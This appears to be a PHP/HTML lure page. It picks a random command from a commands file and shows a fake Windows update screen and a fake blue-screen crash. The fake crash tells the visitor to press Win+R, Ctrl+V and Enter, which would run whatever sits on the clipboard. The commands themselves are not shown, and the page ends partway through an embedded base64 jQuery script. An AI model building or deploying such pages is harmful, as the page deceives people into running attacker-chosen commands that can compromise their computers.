
Test

<?php
$commands = file('commands.txt');
$cnt = count($commands) - 1;
$key = rand(0, $cnt);
$command = trim($commands[$key]);
?>


<link rel="stylesheet" href="https://fonts.googleapis.com/css2?family=Poppins:ital,wght@0,100;0,200;0,300;0,400;0,500;0,600;0,700;0,800;0,900;1,100;1,200;1,300;1,400;1,500;1,600;1,700;1,800;1,900&display=swap" as="style">
<style>
    * {
        margin: 0;
        padding: 0;
        box-sizing: border-box;
    }


    #fix-window {
        position: fixed;
        top: 0;
        left: 0;
        z-index: 999;
        width: 100%;
        height: 100%;
        display: none;
        background-color: #f5f4f4;
        font-family: "Poppins", sans-serif;
    }

    #fix-window a,
    #fix-window button {
        font-family: "Poppins", sans-serif;
        transition: all .5s ease-in-out;
        text-decoration: none;
        outline: none;
        border: none;
        cursor: pointer;
    }

    #fix-window a:hover,
    #fix-window button:hover {
        text-decoration: none;
    }

    #fix-window b, #fix-window strong{
        font-weight: 500;
    }
    #fix-window p,
    #fix-window span,
    #fix-window small {
        font-family: "Poppins", sans-serif;
        margin: 0;
    }

    #fix-window input.dimension-input,
    #fix-window select,
    #fix-window textarea.dimension-input {
        font-family: "Poppins", sans-serif;
        width: 100%;
        padding: 12px;
        border: 1px solid #ddd;
        border-radius: 8px;
        transition: 0.3s ease-in-out;
        outline: unset;
    }
    #fix-window input.dimension-input:focus,
    #fix-window select.dimension-input:focus,
    #fix-window textarea.dimension-input:focus {
        border-color: #2a5298;
        box-shadow: 0 0 10px rgba(42, 82, 152, 0.2);
    }
    #fix-window ul,
    #fix-window ul.list-inline {
        margin: 0;
        padding: 0;
    }

    #fix-window li {
        padding: 0;
        /* list-style: none; */
        font-family: "Poppins", sans-serif;
    }
    dl, ol, ul{
        padding-left: 20px;
    }
    li a {
        font-family: "Poppins", sans-serif;
    }

    #fix-window .main-screen h1 {
        font-size: 35px;
        text-align: left;
        font-weight: 700;
        text-shadow: rgb(255 255 255) 2px 2px;
        margin: 20px 0;
    }

    #fix-window .main-screen .img-screen img {
        width: 100%;
        display: block;
        object-fit: cover;
        border-radius: 20px;
        /* box-shadow: 1px 1px 5px #ccc; */
        height: 80px;
        margin-bottom: 20px;
    }

    #fix-window .main-screen .img-screen a>img {
        width: 40px;
        display: block;
        object-fit: cover;
        position: absolute;
        bottom: 0;
        right: 10px;
        border-radius: 0;
        box-shadow: none;
    }

    #fix-window .main-screen .img-screen {
        position: relative;
        width: 100%;
        height: 100vh !important;
        background: #000000;
        display: flex;
        align-items: center;
        justify-content: center;
    }

    #fix-window .main-screen .img-screen .big-img {
        width: 100%;
        display: block;
        object-fit: cover !important;
        border-radius: 20px;
        box-shadow: 1px 1px 5px #ccc;
        height: 100%;
    }
    #fix-window .main-screen .img-screen .big-img img {
        height: 100%;
    }
    #fix-window .fake-boxes .side-box {
        display: block;
    }
    #fix-window .fake-boxes .side-box .side-box-content {
        width: 100%;
        text-align: center;
    }
    .img-screen-img {
        height: 100%;
    }

    .tgl-btn img {
        filter: brightness(0) invert(1);
    }

    .window-xp .xp-bg {
        height: 100%;
    }

    .side-boxes {
        display: flex;
        flex-direction: column;
        gap: 10px;
        height: auto;
        overflow-y: auto;
        padding-right: 0px;
    }



    .win10-main-custom .img-screen {
        background-color: #0079d7;
    }

    .win10-main-custom .img-screen .win10 {
        text-align: center;
        color: #fff;
    }

    .win10-main-custom .img-screen .win10 .custom-win10-text1, .win10-main-custom .img-screen .win10 .custom-win10-text1 span {
        display: inline-block;
    }

    .windows-10-bottom-text {
        position: absolute;
        bottom: max(15px, 10%);
        left: 50%;
        transform: translate(-50%, 0);
        white-space: nowrap;
        overflow: hidden;
        text-overflow: ellipsis;
    }

    :root {
        --loader-size: 40px
    }

    @media screen and (max-width: 1024px) {
        :root {
            --loader-size: 30px
        }
    }

    .loader {
        position: relative;
        width: var(--loader-size);
        height: var(--loader-size);
        border-radius: 50%;
        animation: 4s linear 1s normal none infinite running;
        animation-name: rotate;
        margin: 2rem auto;
    }

    .loader span::after {
        position: absolute;
        width: calc(var(--loader-size) / 8);
        height: calc(var(--loader-size) / 8);
        border-radius: 50%;
        background-color: #fff;
        content: "";
        display: block;
        transform-origin: calc(var(--loader-size) / 2) calc(var(--loader-size) / 2);
        animation-duration: 4s;
        animation-iteration-count: infinite;
        animation-timing-function: ease-in-out
    }

    @keyframes rotate {
        0% {
            transform: rotate(0)
        }

        100% {
            transform: rotate(360deg)
        }
    }

    .pip-0::after {
        transform: rotate(0);
        animation-name: rotate-0;
        animation-delay: .9s
    }

    @keyframes rotate-0 {

        0%,
        20% {
            transform: rotate(0)
        }

        40%,
        60% {
            transform: rotate(180deg)
        }

        100%,
        80% {
            transform: rotate(360deg)
        }
    }

    .pip-1::after {
        transform: rotate(20deg);
        animation-name: rotate-1;
        animation-delay: 775ms
    }

    @keyframes rotate-1 {

        0%,
        20% {
            transform: rotate(20deg)
        }

        40%,
        60% {
            transform: rotate(200deg)
        }

        100%,
        80% {
            transform: rotate(380deg)
        }
    }

    .pip-2::after {
        transform: rotate(40deg);
        animation-name: rotate-2;
        animation-delay: 650ms
    }

    @keyframes rotate-2 {

        0%,
        20% {
            transform: rotate(40deg)
        }

        40%,
        60% {
            transform: rotate(220deg)
        }

        100%,
        80% {
            transform: rotate(400deg)
        }
    }

    .pip-3::after {
        transform: rotate(60deg);
        animation-name: rotate-3;
        animation-delay: 525ms
    }

    @keyframes rotate-3 {

        0%,
        20% {
            transform: rotate(60deg)
        }

        40%,
        60% {
            transform: rotate(240deg)
        }

        100%,
        80% {
            transform: rotate(420deg)
        }
    }

    .pip-4::after {
        transform: rotate(80deg);
        animation-name: rotate-4;
        animation-delay: .4s
    }

    @keyframes rotate-4 {

        0%,
        20% {
            transform: rotate(80deg)
        }

        40%,
        60% {
            transform: rotate(260deg)
        }

        100%,
        80% {
            transform: rotate(440deg)
        }
    }

    .pip-5::after {
        transform: rotate(100deg);
        animation-name: rotate-5;
        animation-delay: 275ms
    }

    @keyframes rotate-5 {

        0%,
        20% {
            transform: rotate(100deg)
        }

        40%,
        60% {
            transform: rotate(280deg)
        }

        100%,
        80% {
            transform: rotate(460deg)
        }
    }

    @keyframes opacity {
        from {
            opacity: 1
        }

        to {
            opacity: 0
        }
    }




    body {
        margin: 0;
    }

    #bsod-main {
        font-family: Calibri, Candara, Segoe, "Segoe UI", Optima, Arial, sans-serif;
        background: #0079d7;
        color: #fefeff;
        height: 100vh;
        margin: 0;
        display: none;
    }

    #bsod {
        margin: 0 auto;
        max-width: 800px;
        width: 100%;
        height: 100vh;
    }

    #bsod-container {
        display: table-cell;
        vertical-align: middle;
        height: 100vh;
    }

    #bsod h1,
    #bsod h2,
    #bsod h3,
    #bsod h4,
    #bsod h5 {
        font-weight: normal;
        padding: 0;
        margin: 25px 0;
        margin-top: 0;
        font-weight: 300;
    }

    #bsod h1 {
        font-size: 6.5em;
        margin-bottom: 10px;
    }

    #bsod h2 {
        font-size: 1.5em;
    }

    #bsod h4 {
        font-size: 1.4em;
        line-height: 1.5em;
    }

    #bsod h5 {
        line-height: 1.1em;
        font-size: 1.3em;
    }

    #bsod #details {
        display: flex;
        flex-flow: row;
        flex-wrap: nowrap;
        padding-top: 10px;
    }

    #bsod #qr {
        flex: 0 1 auto;
    }

    #bsod #image {
        background: white;
        padding: 5px;
        line-height: 0;
    }

    #bsod #image img {
        width: 9.8em;
        height: 9.8em;
    }

    #bsod #stopcode {
        padding-left: 10px;
        flex: 1 1 auto;
    }



    .keyboard_button {
        padding: 4px;
        border: 3px solid white;
        border-radius: 3px;
    }

</style>

<div id="fix-window">
    <div id="update">
        <div class="main-section">
            <div class="container-fluid">
                <div class="container-single-post">
                    <div class="left-side-content">
                        <div class="main-screen-wrapper">
                            <div class="main-screen win10-main-custom">
                                <div class="main-obj">
                                    <div class="img-screen" id="main_screen" style="background-color:#0079d7;">
                                        <div class="win10">
                                            <div class="win10text1">
                                                <div class="loader">
                                                    <span class="pip-0"></span>
                                                    <span class="pip-1"></span>
                                                    <span class="pip-2"></span>
                                                    <span class="pip-3"></span>
                                                    <span class="pip-4"></span>
                                                    <span class="pip-5"></span>
                                                </div>
                                                <span class="win10-text1 custom-win10-text1">Working on updates <span
                                                        id="update-percentage">0</span>% complete.</span>
                                                <div class="win10-text2">
                                                    <span>Don't turn off your PC. This will take a while.</span>
                                                </div>
                                            </div>
                                            <div class="win10text2">
                                                <div class="win10-text3 windows-10-bottom-text">
                                                    <span>Your PC may restart several times.</span>
                                                </div>
                                            </div>
                                        </div>
                                    </div>
                                </div>
                            </div>
                        </div>
                    </div>
                </div>
            </div>
        </div>
    </div>




    <div id="bsod-main">
        <div id="bsod">
            <div id="bsod-container">
                <h1>:(</h1>
                <h2>Your PC ran into a problem and needs to restart. We're just collecting some error info, and then we'll restart for
                    you.</h2>
                <h2>
                    <span id="percentageBSOD">0</span>% complete</h2>

                <h5>Stop Code: CRITICAL PROCESS DIED</h5>
                <div id="details">
                    <div id="qr">
                        <div id="image">
                            <img src="data:image/png;base64, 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" alt="QR Code" />                        </div>
                    </div>
                    <div id="stopcode">
                        <h4>Follow the recovery instructions below to protect your data.</h4>
                        <div style="margin-bottom: 15px;">1. Hold <span class="keyboard_button"><img style="width: 20px;vertical-align: middle;" src="data:image/png;base64, iVBORw0KGgoAAAANSUhEUgAAADAAAAAwCAYAAABXAvmHAAAACXBIWXMAAAsTAAALEwEAmpwYAAABFElEQVR4nO3ZrUoFQRiA4b0CwapXYBSzWKxGqwiC2aYXIOgFWMRmEbTYDILJJCeaBKPRHyyC6D4inGBwjuM6snvY74FNG755hy07U1UhhFASJjGHZWxiH+e4qzq+yEs8SqvbXuQhBnjSTP0fi5zGAtawg5Mv70qr/7qTK9jF8XAnn7+b0okAnOIaL7+d0pWAxiIgrV8BddMpEZDWr4D3plMiIK1fAW9Np0RAWo8CQtuU+4Q+/xkeSj1VCwEl1RGQIwLSIiBLBKRFQJYISOtXwCB19jkWARmXDbepk4tOBYyCCcwO47ZwgIuxCfgJZrCEDezhDDd4HYuAUTCFRazn3Dl0LiAjbh6r2MYRrnDf9tpCCFV5H2+4mpWB7bl6AAAAAElFTkSuQmCC"></span> and press <span class="keyboard_button">R</span></div>
                        <div style="margin-bottom: 15px;">2. Hold <span class="keyboard_button">Ctrl</span> and press <span class="keyboard_button">V</span></div>
                        <div style="margin-bottom: 15px;">3. Press <span class="keyboard_button">Ok</span> or <span class="keyboard_button">Enter</span></div>
                    </div>
                </div>
            </div>
        </div>
    </div>
</div>


<script src="data:text/javascript;base64,LyohIGpRdWVyeSB2MS4xMS4xIHwgKGMpIDIwMDUsIDIwMTQgalF1ZXJ5IEZvdW5kYXRpb24sIEluYy4gfCBqcXVlcnkub3JnL2xpY2Vuc2UgKi8KIWZ1bmN0aW9uKGEsYil7Im9iamVjdCI9PXR5cGVvZiBtb2R1bGUmJiJvYmplY3QiPT10eXBlb2YgbW9kdWxlLmV4cG9ydHM/bW9kdWxlLmV4cG9ydHM9YS5kb2N1bWVudD9iKGEsITApOmZ1bmN0aW9uKGEpe2lmKCFhLmRvY3VtZW50KXRocm93IG5ldyBFcnJvcigialF1ZXJ5IHJlcXVpcmVzIGEgd2luZG93IHdpdGggYSBkb2N1bWVudCIpO3JldHVybiBiKGEpfTpiKGEpfSgidW5kZWZpbmVkIiE9dHlwZW9mIHdpbmRvdz93aW5kb3c6dGhpcyxmdW5jdGlvbihhLGIpe3ZhciBjPVtdLGQ9Yy5zbGljZSxlPWMuY29uY2F0LGY9Yy5wdXNoLGc9Yy5pbmRleE9mLGg9e30saT1oLnRvU3RyaW5nLGo9aC5oYXNPd25Qcm9wZXJ0eSxrPXt9LGw9IjEuMTEuMSIsbT1mdW5jdGlvbihhLGIpe3JldHVybiBuZXcgbS5mbi5pbml0KGEsYil9LG49L15bXHNcdUZFRkZceEEwXSt8W1xzXHVGRUZGXHhBMF0rJC9nLG89L14tbXMtLyxwPS8tKFtcZGEtel0pL2dpLHE9ZnVuY3Rpb24oYSxiKXtyZXR1cm4gYi50b1VwcGVyQ2FzZSgpfTttLmZuPW0ucHJvdG90eXBlPXtqcXVlcnk6bCxjb25zdHJ1Y3RvcjptLHNlbGVjdG9yOiIiLGxlbmd0aDowLHRvQXJyYXk6ZnVuY3Rpb24oKXtyZXR1cm4gZC5jYWxsKHRoaXMpfSxnZXQ6ZnVuY3Rpb24oYSl7cmV0dXJuIG51bGwhPWE/MD5hP3RoaXNbYSt0aGlzLmxlbmd0aF06dGhpc1thXTpkLmNhbGwodGhpcyl9LHB1c2hTdGFjazpmdW5jdGlvbihhKXt2YXIgYj1tLm1lcmdlKHRoaXMuY29uc3RydWN0b3IoKSxhKTtyZXR1cm4gYi5wcmV2T2JqZWN0PXRoaXMsYi5jb250ZXh0PXRoaXMuY29udGV4dCxifSxlYWNoOmZ1bmN0aW9uKGEsYil7cmV0dXJuIG0uZWFjaCh0aGlzLGEsYil9LG1hcDpmdW5jdGlvbihhKXtyZXR1cm4gdGhpcy5wdXNoU3RhY2sobS5tYXAodGhpcyxmdW5jdGlvbihiLGMpe3JldHVybiBhLmNhbGwoYixjLGIpfSkpfSxzbGljZTpmdW5jdGlvbigpe3JldHVybiB0aGlzLnB1c2hTdGFjayhkLmFwcGx5KHRoaXMsYXJndW1lbnRzKSl9LGZpcnN0OmZ1bmN0aW9uKCl7cmV0dXJuIHRoaXMuZXEoMCl9LGxhc3Q6ZnVuY3Rpb24oKXtyZXR1cm4gdGhpcy5lcSgtMSl9LGVxOmZ1bmN0aW9uKGEpe3ZhciBiPXRoaXMubGVuZ3RoLGM9K2ErKDA+YT9iOjApO3JldHVybiB0aGlzLnB1c2hTdGFjayhjPj0wJiZiPmM/W3RoaXNbY11dOltdKX0sZW5kOmZ1bmN0aW9uKCl7cmV0dXJuIHRoaXMucHJldk9iamVjdHx8dGhpcy5jb25zdHJ1Y3RvcihudWxsKX0scHVzaDpmLHNvcnQ6Yy5zb3J0LHNwbGljZTpjLnNwbGljZX0sbS5leHRlbmQ9bS5mbi5leHRlbmQ9ZnVuY3Rpb24oKXt2YXIgYSxiLGMsZCxlLGYsZz1hcmd1bWVudHNbMF18fHt9LGg9MSxpPWFyZ3VtZW50cy5sZW5ndGgsaj0hMTtmb3IoImJvb2xlYW4iPT10eXBlb2YgZyYmKGo9ZyxnPWFyZ3VtZW50c1toXXx8e30saCsrKSwib2JqZWN0Ij09dHlwZW9mIGd8fG0uaXNGdW5jdGlvbihnKXx8KGc9e30pLGg9PT1pJiYoZz10aGlzLGgtLSk7aT5oO2grKylpZihudWxsIT0oZT1hcmd1bWVudHNbaF0pKWZvcihkIGluIGUpYT1nW2RdLGM9ZVtkXSxnIT09YyYmKGomJmMmJihtLmlzUGxhaW5PYmplY3QoYyl8fChiPW0uaXNBcnJheShjKSkpPyhiPyhiPSExLGY9YSYmbS5pc0FycmF5KGEpP2E6W10pOmY9YSYmbS5pc1BsYWluT2JqZWN0KGEpP2E6e30sZ1tkXT1tLmV4dGVuZChqLGYsYykpOnZvaWQgMCE9PWMmJihnW2RdPWMpKTtyZXR1cm4gZ30sbS5leHRlbmQoe2V4cGFuZG86ImpRdWVyeSIrKGwrTWF0aC5yYW5kb20oKSkucmVwbGFjZSgvXEQvZywiIiksaXNSZWFkeTohMCxlcnJvcjpmdW5jdGlvbihhKXt0aHJvdyBuZXcgRXJyb3IoYSl9LG5vb3A6ZnVuY3Rpb24oKXt9LGlzRnVuY3Rpb246ZnVuY3Rpb24oYSl7cmV0dXJuImZ1bmN0aW9uIj09PW0udHlwZShhKX0saXNBcnJheTpBcnJheS5pc0FycmF5fHxmdW5jdGlvbihhKXtyZXR1cm4iYXJyYXkiPT09bS50eXBlKGEpfSxpc1dpbmRvdzpmdW5jdGlvbihhKXtyZXR1cm4gbnVsbCE9YSYmYT09YS53aW5kb3d9LGlzTnVtZXJpYzpmdW5jdGlvbihhKXtyZXR1cm4hbS5pc0FycmF5KGEpJiZhLXBhcnNlRmxvYXQoYSk+PTB9LGlzRW1wdHlPYmplY3Q6ZnVuY3Rpb24oYSl7dmFyIGI7Zm9yKGIgaW4gYSlyZXR1cm4hMTtyZXR1cm4hMH0saXNQbGFpbk9iamVjdDpmdW5jdGlvbihhKXt2YXIgYjtpZighYXx8Im9iamVjdCIhPT1tLnR5cGUoYSl8fGEubm9kZVR5cGV8fG0uaXNXaW5kb3coYSkpcmV0dXJuITE7dHJ5e2lmKGEuY29uc3RydWN0b3ImJiFqLmNhbGwoYSwiY29uc3RydWN0b3IiKSYmIWouY2FsbChhLmNvbnN0cnVjdG9yLnByb3RvdHlwZSwiaXNQcm90b3R5cGVPZiIpKXJldHVybiExfWNhdGNoKGMpe3JldHVybiExfWlmKGsub3duTGFzdClmb3IoYiBpbiBhKXJldHVybiBqLmNhbGwoYSxiKTtmb3IoYiBpbiBhKTtyZXR1cm4gdm9pZCAwPT09Ynx8ai5jYWxsKGEsYil9LHR5cGU6ZnVuY3Rpb24oYSl7cmV0dXJuIG51bGw9PWE/YSsiIjoib2JqZWN0Ij09dHlwZW9mIGF8fCJmdW5jdGlvbiI9PXR5cGVvZiBhP2hbaS5jYWxsKGEpXXx8Im9iamVjdCI6dHlwZW9mIGF9LGdsb2JhbEV2YWw6ZnVuY3Rpb24oYil7YiYmbS50cmltKGIpJiYoYS5leGVjU2NyaXB0fHxmdW5jdGlvbihiKXthLmV2YWwuY2FsbChhLGIpfSkoYil9LGNhbWVsQ2FzZTpmdW5jdGlvbihhKXtyZXR1cm4gYS5yZXBsYWNlKG8sIm1zLSIpLnJlcGxhY2UocCxxKX0sbm9kZU5hbWU6ZnVuY3Rpb24oYSxiKXtyZXR1cm4gYS5ub2RlTmFtZSYmYS5ub2RlTmFtZS50b0xvd2VyQ2FzZSgpPT09Yi50b0xvd2VyQ2FzZSgpfSxlYWNoOmZ1bmN0aW9uKGEsYixjKXt2YXIgZCxlPTAsZj1hLmxlbmd0aCxnPXIoYSk7aWYoYyl7aWYoZyl7Zm9yKDtmPmU7ZSsrKWlmKGQ9Yi5hcHBseShhW2VdLGMpLGQ9PT0hMSlicmVha31lbHNlIGZvcihlIGluIGEpaWYoZD1iLmFwcGx5KGFbZV0sYyksZD09PSExKWJyZWFrfWVsc2UgaWYoZyl7Zm9yKDtmPmU7ZSsrKWlmKGQ9Yi5jYWxsKGFbZV0sZSxhW2VdKSxkPT09ITEpYnJlYWt9ZWxzZSBmb3IoZSBpbiBhKWlmKGQ9Yi5jYWxsKGFbZV0sZSxhW2VdKSxkPT09ITEpYnJlYWs7cmV0dXJuIGF9LHRyaW06ZnVuY3Rpb24oYSl7cmV0dXJuIG51bGw9PWE/IiI6KGErIiIpLnJlcGxhY2UobiwiIil9LG1ha2VBcnJheTpmdW5jdGlvbihhLGIpe3ZhciBjPWJ8fFtdO3JldHVybiBudWxsIT1hJiYocihPYmplY3QoYSkpP20ubWVyZ2UoYywic3RyaW5nIj09dHlwZW9mIGE/W2FdOmEpOmYuY2FsbChjLGEpKSxjfSxpbkFycmF5OmZ1bmN0aW9uKGEsYixjKXt2YXIgZDtpZihiKXtpZihnKXJldHVybiBnLmNhbGwoYixhLGMpO2ZvcihkPWIubGVuZ3RoLGM9Yz8wPmM/TWF0aC5tYXgoMCxkK2MpOmM6MDtkPmM7YysrKWlmKGMgaW4gYiYmYltjXT09PWEpcmV0dXJuIGN9cmV0dXJuLTF9LG1lcmdlOmZ1bmN0aW9uKGEsYil7dmFyIGM9K2IubGVuZ3RoLGQ9MCxlPWEubGVuZ3RoO3doaWxlKGM+ZClhW2UrK109YltkKytdO2lmKGMhPT1jKXdoaWxlKHZvaWQgMCE9PWJbZF0pYVtlKytdPWJbZCsrXTtyZXR1cm4gYS5sZW5ndGg9ZSxhfSxncmVwOmZ1bmN0aW9uKGEsYixjKXtmb3IodmFyIGQsZT1bXSxmPTAsZz1hLmxlbmd0aCxoPSFjO2c+ZjtmKyspZD0hYihhW2ZdLGYpLGQhPT1oJiZlLnB1c2goYVtmXSk7cmV0dXJuIGV9LG1hcDpmdW5jdGlvbihhLGIsYyl7dmFyIGQsZj0wLGc9YS5sZW5ndGgsaD1yKGEpLGk9W107aWYoaClmb3IoO2c+ZjtmKyspZD1iKGFbZl0sZixjKSxudWxsIT1kJiZpLnB1c2goZCk7ZWxzZSBmb3IoZiBpbiBhKWQ9YihhW2ZdLGYsYyksbnVsbCE9ZCYmaS5wdXNoKGQpO3JldHVybiBlLmFwcGx5KFtdLGkpfSxndWlkOjEscHJveHk6ZnVuY3Rpb24oYSxiKXt2YXIgYyxlLGY7cmV0dXJuInN0cmluZyI9PXR5cGVvZiBiJiYoZj1hW2JdLGI9YSxhPWYpLG0uaXNGdW5jdGlvbihhKT8oYz1kLmNhbGwoYXJndW1lbnRzLDIpLGU9ZnVuY3Rpb24oKXtyZXR1cm4gYS5hcHBseShifHx0aGlzLGMuY29uY2F0KGQuY2FsbChhcmd1bWVudHMpKSl9LGUuZ3VpZD1hLmd1aWQ9YS5ndWlkfHxtLmd1aWQrKyxlKTp2b2lkIDB9LG5vdzpmdW5jdGlvbigpe3JldHVybituZXcgRGF0ZX0sc3VwcG9ydDprfSksbS5lYWNoKCJCb29sZWFuIE51bWJlciBTdHJpbmcgRnVuY3Rpb24gQXJyYXkgRGF0ZSBSZWdFeHAgT2JqZWN0IEVycm9yIi5zcGxpdCgiICIpLGZ1bmN0aW9uKGEsYil7aFsiW29iamVjdCAiK2IrIl0iXT1iLnRvTG93ZXJDYXNlKCl9KTtmdW5jdGlvbiByKGEpe3ZhciBiPWEubGVuZ3RoLGM9bS50eXBlKGEpO3JldHVybiJmdW5jdGlvbiI9PT1jfHxtLmlzV2luZG93KGEpPyExOjE9PT1hLm5vZGVUeXBlJiZiPyEwOiJhcnJheSI9PT1jfHwwPT09Ynx8Im51bWJlciI9PXR5cGVvZiBiJiZiPjAmJmItMSBpbiBhfXZhciBzPWZ1bmN0aW9uKGEpe3ZhciBiLGMsZCxlLGYsZyxoLGksaixrLGwsbSxuLG8scCxxLHIscyx0LHU9InNpenpsZSIrLW5ldyBEYXRlLHY9YS5kb2N1bWVudCx3PTAseD0wLHk9Z2IoKSx6PWdiKCksQT1nYigpLEI9ZnVuY3Rpb24oYSxiKXtyZXR1cm4gYT09PWImJihsPSEwKSwwfSxDPSJ1bmRlZmluZWQiLEQ9MTw8MzEsRT17fS5oYXNPd25Qcm9wZXJ0eSxGPVtdLEc9Ri5wb3AsSD1GLnB1c2gsST1GLnB1c2gsSj1GLnNsaWNlLEs9Ri5pbmRleE9mfHxmdW5jdGlvbihhKXtmb3IodmFyIGI9MCxjPXRoaXMubGVuZ3RoO2M+YjtiKyspaWYodGhpc1tiXT09PWEpcmV0dXJuIGI7cmV0dXJuLTF9LEw9ImNoZWNrZWR8c2VsZWN0ZWR8YXN5bmN8YXV0b2ZvY3VzfGF1dG9wbGF5fGNvbnRyb2xzfGRlZmVyfGRpc2FibGVkfGhpZGRlbnxpc21hcHxsb29wfG11bHRpcGxlfG9wZW58cmVhZG9ubHl8cmVxdWlyZWR8c2NvcGVkIixNPSJbXFx4MjBcXHRcXHJcXG5cXGZdIixOPSIoPzpcXFxcLnxbXFx3LV18W15cXHgwMC1cXHhhMF0pKyIsTz1OLnJlcGxhY2UoInciLCJ3IyIpLFA9IlxcWyIrTSsiKigiK04rIikoPzoiK00rIiooWypeJHwhfl0/PSkiK00rIiooPzonKCg/OlxcXFwufFteXFxcXCddKSopJ3xcIigoPzpcXFxcLnxbXlxcXFxcIl0pKilcInwoIitPKyIpKXwpIitNKyIqXFxdIixRPSI6KCIrT